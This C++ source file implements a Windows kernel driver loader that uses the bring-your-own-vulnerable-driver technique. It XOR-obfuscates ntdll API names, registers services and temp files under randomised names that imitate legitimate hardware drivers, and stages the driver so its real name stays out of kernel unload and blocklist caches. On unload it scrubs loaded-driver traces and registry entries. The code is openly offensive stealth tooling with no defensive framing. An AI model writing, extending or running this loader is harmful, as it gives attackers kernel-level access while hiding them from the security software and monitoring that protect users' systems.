#include "driver_loader.h"
#include "../stealth/stealth.h"
#include <cstdio>
#include <vector>

HANDLE DriverLoader::hDevice = INVALID_HANDLE_VALUE;
bool DriverLoader::driverLoaded = false;
bool DriverLoader::serviceCreated = false;
std::wstring DriverLoader::s_serviceName;
std::wstring DriverLoader::s_serviceRegPath;
std::wstring DriverLoader::s_loadedFileName;
std::wstring DriverLoader::s_tempDriverPath;
uint32_t DriverLoader::s_loadedTimeStamp = 0;
uint64_t DriverLoader::s_lastStart = 0;
uint64_t DriverLoader::s_lastEnd = 0;
std::wstring DriverLoader::s_lastName;
pNtLoadDriver DriverLoader::NtLoadDriver = nullptr;
pNtUnloadDriver DriverLoader::NtUnloadDriver = nullptr;
pRtlInitUnicodeString DriverLoader::RtlInitUnicodeString = nullptr;
pRtlAdjustPrivilege DriverLoader::RtlAdjustPrivilege = nullptr;

bool DriverLoader::LoadNtFunctions() {
    HMODULE hNtdll = GetModuleHandleW(L"ntdll.dll");
    if (!hNtdll) {
        hNtdll = LoadLibraryW(L"ntdll.dll");
        if (!hNtdll) return false;
    }

    static const uint8_t enc_NtLoadDriver[] = {
        'N'^0x5A, 't'^0x5A, 'L'^0x5A, 'o'^0x5A, 'a'^0x5A, 'd'^0x5A,
        'D'^0x5A, 'r'^0x5A, 'i'^0x5A, 'v'^0x5A, 'e'^0x5A, 'r'^0x5A
    };
    static const uint8_t enc_NtUnloadDriver[] = {
        'N'^0x5A, 't'^0x5A, 'U'^0x5A, 'n'^0x5A, 'l'^0x5A, 'o'^0x5A,
        'a'^0x5A, 'd'^0x5A, 'D'^0x5A, 'r'^0x5A, 'i'^0x5A, 'v'^0x5A,
        'e'^0x5A, 'r'^0x5A
    };
    static const uint8_t enc_RtlInitUnicodeString[] = {
        'R'^0x5A, 't'^0x5A, 'l'^0x5A, 'I'^0x5A, 'n'^0x5A, 'i'^0x5A,
        't'^0x5A, 'U'^0x5A, 'n'^0x5A, 'i'^0x5A, 'c'^0x5A, 'o'^0x5A,
        'd'^0x5A, 'e'^0x5A, 'S'^0x5A, 't'^0x5A, 'r'^0x5A, 'i'^0x5A,
        'n'^0x5A, 'g'^0x5A
    };

    auto decode = [](const uint8_t* enc, size_t len, uint8_t key) -> Stealth::DeobfuscatedString {
        Stealth::DeobfuscatedString s;
        s.len = len;
        for (size_t i = 0; i < len; i++) s.buf[i] = enc[i] ^ key;
        s.buf[len] = 0;
        return s;
    };

    auto nld = decode(enc_NtLoadDriver, sizeof(enc_NtLoadDriver), 0x5A);
    auto nud = decode(enc_NtUnloadDriver, sizeof(enc_NtUnloadDriver), 0x5A);
    auto rius = decode(enc_RtlInitUnicodeString, sizeof(enc_RtlInitUnicodeString), 0x5A);

    NtLoadDriver = (pNtLoadDriver)GetProcAddress(hNtdll, nld.c_str());
    NtUnloadDriver = (pNtUnloadDriver)GetProcAddress(hNtdll, nud.c_str());
    RtlInitUnicodeString = (pRtlInitUnicodeString)GetProcAddress(hNtdll, rius.c_str());

    auto rapName = Stealth::GetKernelAPIName(Stealth::KernelAPI::RtlAdjustPrivilege);
    RtlAdjustPrivilege = (pRtlAdjustPrivilege)GetProcAddress(hNtdll, rapName.c_str());

    if (!NtLoadDriver || !NtUnloadDriver || !RtlInitUnicodeString || !RtlAdjustPrivilege) {
        return false;
    }

    return true;
}

bool DriverLoader::EnableLoadDriverPrivilege() {
    if (!RtlAdjustPrivilege) return false;

    ULONG wasEnabled = 0;
    NTSTATUS status = RtlAdjustPrivilege(SE_LOAD_DRIVER_PRIVILEGE, TRUE, FALSE, &wasEnabled);

    if (!NT_SUCCESS(status)) return false;

    return true;
}

static uint32_t ReadPeTimeStamp(const std::wstring& path) {
    HANDLE f = CreateFileW(path.c_str(), GENERIC_READ, FILE_SHARE_READ, nullptr,
                           OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, nullptr);
    if (f == INVALID_HANDLE_VALUE) return 0;
    uint8_t hdr[0x400]{};
    DWORD got = 0;
    BOOL ok = ReadFile(f, hdr, sizeof(hdr), &got, nullptr);
    CloseHandle(f);
    if (!ok || got < sizeof(IMAGE_DOS_HEADER) + sizeof(IMAGE_NT_HEADERS64)) return 0;
    auto* dos = reinterpret_cast<const IMAGE_DOS_HEADER*>(hdr);
    if (dos->e_magic != IMAGE_DOS_SIGNATURE || dos->e_lfanew <= 0 ||
        (DWORD)dos->e_lfanew + sizeof(IMAGE_NT_HEADERS64) > got) return 0;
    auto* nt = reinterpret_cast<const IMAGE_NT_HEADERS64*>(hdr + dos->e_lfanew);
    if (nt->Signature != IMAGE_NT_SIGNATURE) return 0;
    return nt->FileHeader.TimeDateStamp;
}

bool DriverLoader::CreateDriverService(const std::wstring& driverPath) {
    ULONGLONG rnd = GetTickCount64() ^ ((ULONGLONG)GetCurrentProcessId() << 17) ^ ((ULONGLONG)GetCurrentThreadId() << 5) ^ __rdtsc();
    if (s_serviceName.empty()) {
        static const wchar_t* const kSvcPrefixes[] = {
            L"WdfHid", L"HidKbd", L"AcpiEc", L"PciBus", L"VmbHid", L"MsAhci"
        };
        const wchar_t* pfx = kSvcPrefixes[(size_t)((rnd >> 8) % _countof(kSvcPrefixes))];
        wchar_t tmp[32]{};
        _snwprintf_s(tmp, _countof(tmp), _TRUNCATE, L"%ls%06X", pfx, (unsigned)(rnd & 0xFFFFFFu));
        s_serviceName = tmp;
        s_serviceRegPath = L"\\Registry\\Machine\\System\\CurrentControlSet\\Services\\";
        s_serviceRegPath += s_serviceName;
    }

    /* Stage under a randomized benign filename so the original BYOVD filename
     * never enters Registry ImagePath, PiDDBCache, HashBucket, or MmUnloadedDrivers. */
    std::wstring loadTarget = driverPath;
    s_tempDriverPath.clear();
    wchar_t tmpDir[MAX_PATH]{};
    DWORD tdLen = GetTempPathW(_countof(tmpDir), tmpDir);
    if (tdLen > 0 && tdLen < _countof(tmpDir) - 32) {
        static const wchar_t* const kFilePrefixes[] = {
            L"wdfms", L"hidusb", L"acpipm", L"pcibus", L"vmbus", L"storhv"
        };
        const wchar_t* fpfx = kFilePrefixes[(size_t)((rnd >> 20) % _countof(kFilePrefixes))];
        wchar_t randFile[32]{};
        _snwprintf_s(randFile, _countof(randFile), _TRUNCATE, L"%ls_%06X.sys", fpfx, (unsigned)((rnd >> 12) & 0xFFFFFFu));
        std::wstring dst = tmpDir;
        dst += randFile;
        if (CopyFileW(driverPath.c_str(), dst.c_str(), FALSE)) {
            loadTarget = dst;
            s_tempDriverPath = dst;
        }
    }

    size_t sl = loadTarget.find_last_of(L"\\/");
    s_loadedFileName = (sl == std::wstring::npos) ? loadTarget : loadTarget.substr(sl + 1);
    s_loadedTimeStamp = ReadPeTimeStamp(loadTarget);

    HKEY hKey;
    std::wstring servicePath = L"System\\CurrentControlSet\\Services\\";
    servicePath += s_serviceName;

    LONG result = RegCreateKeyExW(
        HKEY_LOCAL_MACHINE,
        servicePath.c_str(),
        0,
        nullptr,
        REG_OPTION_NON_VOLATILE,
        KEY_ALL_ACCESS,
        nullptr,
        &hKey,
        nullptr
    );

    if (result != ERROR_SUCCESS) {
        if (!s_tempDriverPath.empty()) { Stealth::DeleteDriverFile(s_tempDriverPath.c_str()); s_tempDriverPath.clear(); }
        return false;
    }

    wchar_t fullPath[MAX_PATH * 2]{};
    DWORD fullLen = GetFullPathNameW(loadTarget.c_str(), _countof(fullPath), fullPath, nullptr);
    std::wstring imagePath = L"\\??\\";
    imagePath += (fullLen > 0 && fullLen < _countof(fullPath)) ? fullPath : loadTarget;

    result = RegSetValueExW(hKey, L"ImagePath", 0, REG_SZ,
        (BYTE*)imagePath.c_str(), (DWORD)((imagePath.length() + 1) * sizeof(wchar_t)));

    if (result != ERROR_SUCCESS) {
        RegCloseKey(hKey);
        return false;
    }

    DWORD type = 1;
    RegSetValueExW(hKey, L"Type", 0, REG_DWORD, (BYTE*)&type, sizeof(DWORD));

    DWORD start = 3;
    RegSetValueExW(hKey, L"Start", 0, REG_DWORD, (BYTE*)&start, sizeof(DWORD));

    DWORD errorControl = 1;
    RegSetValueExW(hKey, L"ErrorControl", 0, REG_DWORD, (BYTE*)&errorControl, sizeof(DWORD));

    RegCloseKey(hKey);
    serviceCreated = true;
    return true;
}

void DriverLoader::DeleteDriverService() {
    if (!serviceCreated && s_serviceName.empty()) return;

    std::wstring servicePath = L"System\\CurrentControlSet\\Services\\";
    servicePath += s_serviceName.empty() ? DRIVER_NAME : s_serviceName;

    RegDeleteTreeW(HKEY_LOCAL_MACHINE, servicePath.c_str());
    serviceCreated = false;
}

bool DriverLoader::LoadDriverInternal() {
    if (!NtLoadDriver || !RtlInitUnicodeString || s_serviceRegPath.empty()) return false;

    UNICODE_STRING serviceNameUs;
    RtlInitUnicodeString(&serviceNameUs, s_serviceRegPath.c_str());

    NTSTATUS status = NtLoadDriver(&serviceNameUs);

    if (NT_SUCCESS(status) || status == 0xC000010E) {
        driverLoaded = true;
        return true;
    }

    return false;
}

void DriverLoader::UnloadDriverInternal() {
    if (!driverLoaded) return;
    if (!NtUnloadDriver || !RtlInitUnicodeString || s_serviceRegPath.empty()) return;

    UNICODE_STRING serviceNameUs;
    RtlInitUnicodeString(&serviceNameUs, s_serviceRegPath.c_str());

    NtUnloadDriver(&serviceNameUs);
    driverLoaded = false;
}

bool DriverLoader::OpenDevice() {
    hDevice = CreateFileW(
        DEVICE_NAME,
        GENERIC_READ | GENERIC_WRITE,
        FILE_SHARE_READ | FILE_SHARE_WRITE,
        nullptr,
        OPEN_EXISTING,
        FILE_ATTRIBUTE_NORMAL,
        nullptr
    );

    if (hDevice == INVALID_HANDLE_VALUE) return false;

    return true;
}

void DriverLoader::CloseDevice() {
    if (hDevice != INVALID_HANDLE_VALUE) {
        CloseHandle(hDevice);
        hDevice = INVALID_HANDLE_VALUE;
    }
}

bool DriverLoader::Load(const std::wstring& driverPath) {
    if (!LoadNtFunctions()) return false;

    if (OpenDevice()) {
        driverLoaded = true;
        return true;
    }

    // Zero-disk: no path and device not present → cannot load.
    if (driverPath.empty()) return false;

    if (!EnableLoadDriverPrivilege()) return false;

    if (!CreateDriverService(driverPath)) return false;

    if (!LoadDriverInternal()) {
        DeleteDriverService();
        return false;
    }

    Stealth::RandomSleep(50, 150);

    if (!OpenDevice()) {
        UnloadDriverInternal();
        DeleteDriverService();
        if (!s_tempDriverPath.empty()) { Stealth::DeleteDriverFile(s_tempDriverPath.c_str()); s_tempDriverPath.clear(); }
        return false;
    }

    return true;
}

void DriverLoader::GetLastUnloadedInfo(uint64_t* startOut, uint64_t* endOut, std::wstring* nameOut) {
    if (startOut) *startOut = s_lastStart;
    if (endOut) *endOut = s_lastEnd;
    if (nameOut) *nameOut = s_lastName;
}

void DriverLoader::Unload() {
    s_lastStart = 0;
    s_lastEnd = 0;
    s_lastName = s_loadedFileName;
    if (hDevice != INVALID_HANDLE_VALUE) {
        Stealth::ResolveLoadedDriverRange(hDevice, s_loadedFileName, &s_lastStart, &s_lastEnd);
        Stealth::CleanLoadedDriverTraces(hDevice, s_loadedFileName, s_loadedTimeStamp);
    }
    CloseDevice();
    UnloadDriverInternal();
    DeleteDriverService();
    if (!s_tempDriverPath.empty()) {
        Stealth::DeleteDriverFile(s_tempDriverPath.c_str());
        s_tempDriverPath.clear();
    }

    Stealth::ScrubRegistry(s_serviceName);
    Stealth::CleanAllTraces();
    s_serviceName.clear();
    s_serviceRegPath.clear();
    s_loadedFileName.clear();
    s_loadedTimeStamp = 0;
}

bool DriverLoader::IsLoaded() {
    return hDevice != INVALID_HANDLE_VALUE;
}

HANDLE DriverLoader::GetDeviceHandle() {
    return hDevice;
}
